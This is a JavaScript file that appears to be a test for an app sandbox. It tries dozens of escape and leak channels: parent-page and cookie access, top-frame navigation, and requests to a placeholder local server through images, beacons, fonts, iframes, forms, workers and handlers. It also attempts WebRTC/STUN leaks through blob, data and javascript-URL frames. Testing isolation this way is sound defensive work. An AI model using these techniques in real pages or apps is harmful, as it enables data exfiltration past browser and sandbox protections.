// SPDX-License-Identifier: AGPL-3.0-or-later
// An app that tries to get out of its box. What reaches the second server, or the UDP port,
// has left it.
const R = {}, X = "http://127.0.0.1:NET/", S = "STUN";
const t = (name, f) => { try { const v = f(); R[name] = v === undefined ? "tried" : "got"; } catch { R[name] = "blocked"; } };
const add = (tag, o) => { const e = document.createElement(tag); Object.assign(e, o); document.body.append(e); return e; };
const rtc = "{const p=new RTCPeerConnection({iceServers:[{urls:'stun:" + S + "'}]});p.createDataChannel('x');"
  + "p.createOffer().then(o=>p.setLocalDescription(o))}";
const calls = (P) => { const p = new P({ iceServers: [{ urls: "stun:" + S }] }); p.createDataChannel("x");
  p.createOffer().then((o) => p.setLocalDescription(o)); };
t("page", () => parent.document.title);
t("token", () => parent.sessionStorage.length);
t("storage", () => localStorage.length);
t("cookies", () => document.cookie.length);
t("window", () => { if (!open(X + "window")) throw 1; return 1; });
t("move the page", () => { top.location = X + "top"; });
t("image", () => { new Image().src = X + "image"; });
t("beacon", () => { navigator.sendBeacon(X + "beacon", "x"); });
t("script", () => { add("script", { src: X + "script" }); });
t("inline script", () => { add("script", { textContent: "fetch('" + X + "inline',{mode:'no-cors'})" }); });
t("style", () => { add("link", { rel: "stylesheet", href: X + "style" }); });
t("style image", () => { add("style", { textContent: "body{background:url(" + X + "background)}"
  + "@font-face{font-family:q;src:url(" + X + "font)}p{font-family:q}" }); });
t("prefetch", () => { add("link", { rel: "prefetch", href: X + "prefetch" }); });
t("preconnect", () => { add("link", { rel: "preload", as: "image", href: X + "preload" }); });
t("frame", () => { add("iframe", { src: X + "frame" }); });
t("object", () => { add("object", { data: X + "object" }); });
t("video", () => { add("video", { src: X + "video", preload: "auto" }).load(); });
t("form", () => { add("form", { action: X + "form" }).submit(); });
t("websocket", () => { new WebSocket(X.replace("http", "ws") + "websocket"); });
t("events", () => { new EventSource(X + "events"); });
t("import", () => { import(X + "import").catch(() => 0); });
t("worker", () => { new Worker(URL.createObjectURL(new Blob(["fetch('" + X + "worker',{mode:'no-cors'})"]))); });
t("handler", () => { add("img", { src: "data:," }).setAttribute("onerror", "fetch('" + X + "handler',{mode:'no-cors'});" + rtc); });
fetch(X + "fetch", { mode: "no-cors" }).catch(() => 0);
t("webrtc", () => calls(RTCPeerConnection));
t("webrtc, old name", () => calls(webkitRTCPeerConnection));
t("webrtc, a kept class", () => { new (RTCRtpSender.prototype.constructor)(); });
t("webrtc, module", () => { add("script", { type: "module", textContent: rtc }); });
t("webrtc, script", () => { add("script", { textContent: rtc }); });
if (parent === top || self === top) {
  t("webrtc, blank frame", () => calls(add("iframe", {}).contentWindow.RTCPeerConnection));
  t("webrtc, text frame", () => { add("iframe", { srcdoc: "<script>" + rtc + "<\/script>" }); });
  t("webrtc, blob frame", () => { add("iframe", { src: URL.createObjectURL(new Blob(["<script>" + rtc + "<\/script>"],
    { type: "text/html" })) }); });
  t("webrtc, data frame", () => { add("iframe", { src: "data:text/html,<script>" + encodeURIComponent(rtc) + "<\/script>" }); });
  t("webrtc, javascript frame", () => { add("iframe", { src: "javascript:" + encodeURIComponent(rtc) }); });
}
setTimeout(() => { document.title = JSON.stringify(R); document.body.dataset.said = JSON.stringify(R); }, 1500);
setTimeout(() => add("meta", { httpEquiv: "refresh", content: "0;url=" + X + "refresh" }), 2500);
setTimeout(() => { location.href = X + "move"; }, 3500);
